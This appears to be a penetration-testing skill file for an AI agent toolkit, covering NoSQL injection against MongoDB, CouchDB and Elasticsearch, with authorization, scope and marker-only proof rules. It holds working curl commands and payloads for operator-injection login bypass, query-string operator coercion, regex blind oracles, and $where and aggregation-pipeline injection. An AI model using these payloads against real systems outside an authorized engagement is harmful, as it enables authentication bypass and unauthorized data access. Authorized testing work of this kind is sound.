---
name: vuln-nosql
description: "Find NoSQL injection in document stores and search backends: operator injection in JSON bodies and query strings, boolean and regex-based blind extraction, server-side $where execution, and aggregation-pipeline injection, with a marker document as proof. Triggers: 'nosql', 'nosql injection', 'mongodb', 'mongo', '$ne', '$gt', '$regex', '$where', 'couchdb', 'elasticsearch injection', 'json body injection', 'operator injection'."
attack: [T1190]
cwe: [CWE-943, CWE-20]
wstg: [WSTG-INPV-05]
last_reviewed: 2026-12-15
risk: high
intensity: [stealth, balanced, aggressive]
---

# NoSQL injection

`vuln-sqli` covers SQL. This covers document stores and JSON-shaped query layers — MongoDB
first, then CouchDB and Elasticsearch/Lucene. The mechanics differ from SQL in one decisive
way: the payload is usually a **JSON object or an array**, not a quoted string, so a WAF that
inspects string values never sees it.

Out of scope here: authentication and authorization decisions themselves (`vuln-auth-session`,
`vuln-bfla`), and data extraction beyond a marker — the proof is a marker document, a count,
or a schema, never the client's records.

## Preconditions

- Engagement initialized (`engagement-start`), target in `scope.txt`
- A JSON API or a search endpoint that reaches a document store (from `recon-web` /
  `vuln-api-inventory`)
- A test account and, where available, a test tenant whose data you may modify
- Auth profile if the endpoint is authenticated:
  `python scripts/kratos-auth.py set app --cookie '<value>'` + `KRATOS_AUTH=app kx '<cmd>'`

## Phases

### Phase 1 — Identify the data layer

```bash
docker exec kratos-tools bash -lc 'curl -s -i "https://TARGET/api/products?category=food" | head -40'
```

Signals that a payload will land in a document store: error strings (`MongoError`,
`CastError`, `UnhandledPromiseRejection`), `_id`/`ObjectId` in responses, `$`-prefixed query
parameters echoed in errors, `Lucene`/`Elasticsearch` query markers, and pagination done with
`skip`/`limit`.

### Phase 2 — Operator injection in JSON bodies

The canonical login bypass. Send the object instead of the string:

```bash
docker exec kratos-tools bash -lc 'curl -s -i -X POST https://TARGET/api/login -H "Content-Type: application/json" --data "{\"username\":{\"\$ne\":null},\"password\":{\"\$ne\":null}}"' | tee /workspace/logs/nosql/op-login.txt
```

Variants worth a single request each: `{"$gt":""}`, `{"$regex":"^a"}`, `{"$in":["admin"]}`,
and an array (`{"username":["admin","x"],"password":["y","x"]}`) — an array is the classic
parser-confusion shape where `$ne` is rejected.

### Phase 3 — Query-string and form encoding

Many frameworks coerce `user[$ne]=x` into an object before the driver sees it:

```bash
docker exec kratos-tools bash -lc 'curl -s -i "https://TARGET/api/products?price%5B%24gt%5D=0&category=food"'
```

Also try `?id[$regex]=^1`, `?id[$ne]=0`, and a duplicated parameter (`?id=1&id=2`).

### Phase 4 — Blind extraction, paced

A boolean or regex oracle is enough to prove the class without dumping data:

```bash
docker exec kratos-tools bash -lc 'curl -s -o /dev/null -w "%{http_code} %{size_download}\n" "https://TARGET/api/users?name%5B%24regex%5D=%5Ea"'
```

Two requests with a true/false regex pair is the proof. Do not enumerate field values beyond
confirming the oracle; a count or a marker is the artifact. Rate stays inside the engagement's
intensity profile (`kx` clamps it).

### Phase 5 — Server-side execution and pipeline injection

- **`$where` / `$function`** — only if the deployment allows server-side JavaScript. Proof:
  a comparison that changes the response, or a marker written to a field you own.
- **Aggregation injection** — `$lookup`, `$unionWith`, `$merge` injected through a user-controlled
  pipeline stage. `$merge`/`$out` are state-changing: `KRATOS_BLAST_RADIUS` and `KRATOS_ROLLBACK`
  are required, and they are validated by `kx` (exit 4).
- **Sort/limit injection** — `sort[$where]=...`, negative limits, `$natural`.

### Phase 6 — Confirm and bound the impact

State exactly what the payload reached: authentication bypass, filter bypass (seeing objects
outside the intended set), or write access. A filter bypass on a list endpoint that returns
more rows than the UI shows is an authorization finding too — note it for `vuln-idor` rather
than claiming data theft here.

## Expected output

A `401 -> 200` on the operator login, a row count that changes with a regex oracle, or a marker
document written to a collection you own. Injection that is blocked by a validator is recorded
as `E0-negative` with the payload that was rejected.

## Evidence

Save under `.pentest/engagement/<target>/evidence/vuln-nosql-<object>/`:

- `request.txt` / `response.txt` — the exact JSON body and the response that proves it
- `payload.txt` — every operator variant tried and its result, including rejections
- `README.md` — endpoint, parameter, data layer inferred, and the interpretation

## PoC

**Proof-first policy — default to a benign marker, then continue as the finding and scope require.**

- Default proof: `{"$ne":null}` on the login endpoint returning `200` with a token for the test
  account, or a marker document `{"marker":"pwned-<engagement_id>"}` written to a collection you
  are permitted to modify (with blast radius and rollback recorded).
- Blind: a true/false regex pair whose response differs consistently.
- A marker is the cheapest unambiguous evidence, not a ceiling.

## Continuation

- Authentication bypass → `vuln-auth-session` and `vuln-bfla` to test what the bypassed identity
  can reach; condition: test account only.
- Cross-tenant document access → `vuln-idor`; condition: the objects belong to the client's test
  tenant and you read a marker or a count, not records.
- Write-capable pipeline (`$merge`, `$out`) → treat as state-changing: blast radius plus rollback,
  and never against production data without the engagement's authorization.
- Continuation is authorized by the engagement record, not by a chat message.

## Next phase

- → `vuln-sqli` (SQL endpoints on the same host)
- → `vuln-api-inventory` (other JSON endpoints taking a filter object)
- → `report-generation` when testing is complete

## Definition of done

- [ ] Operator injection/boolean/regex/where/aggregation probes evidenced with a marker document saved.
- [ ] Scope-cited evidence under `evidence/` and an entry in `findings.md` (or a recorded negative probe); coverage state updated.

## Limitations

- Blind extraction is time-based/noisy; document-store version/parser differences affect payloads; no production data reads beyond the marker.

## References

- OWASP WSTG — Testing for NoSQL injection: https://owasp.org/www-project-web-security-testing-guide/
- MongoDB — `$where` and server-side JavaScript: https://www.mongodb.com/docs/manual/reference/operator/query/where/
- PortSwigger — NoSQL injection: https://portswigger.net/web-security/nosql-injection
